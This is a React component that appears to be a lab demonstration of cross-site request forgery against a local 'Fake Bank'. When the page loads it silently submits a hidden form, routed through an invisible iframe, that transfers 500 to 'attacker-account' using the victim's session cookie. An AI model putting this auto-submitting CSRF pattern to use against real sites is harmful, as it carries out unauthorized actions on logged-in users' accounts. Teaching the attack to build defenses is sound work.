import { useEffect } from "react";

/**
 * Silent CSRF attacker page using hidden iframe as the form target.
 * When this page loads, it will automatically submit the form to
 * http://localhost:8080/transfer and the browser will include the
 * victim's JSESSIONID cookie for that domain.
 */
function App() {
  useEffect(() => {
    const form = document.getElementById("attack-form");
    if (form) {
      form.submit();
    }
  }, []);

  return (
    <div>
      <h1>😈 Evil CSRF Demo (iframe, silent)</h1>
      <p>
        If you are logged in to the Fake Bank at <code>http://localhost:8080/login</code>,
        this page will silently send a transfer request using your session.
      </p>

      {/* Hidden iframe as the target of the form, so the main page does not navigate */}
      <iframe
        id="stealth-frame"
        name="stealth-frame"
        style={{ display: "none" }}
        title="stealth"
      />

      {/* CSRF attack form targeting the hidden iframe */}
      <form
        id="attack-form"
        method="POST"
        action="http://localhost:8080/transfer"
        target="stealth-frame"
      >
        <input type="hidden" name="to" value="attacker-account" />
        <input type="hidden" name="amount" value="500" />
      </form>
    </div>
  );
}

export default App;
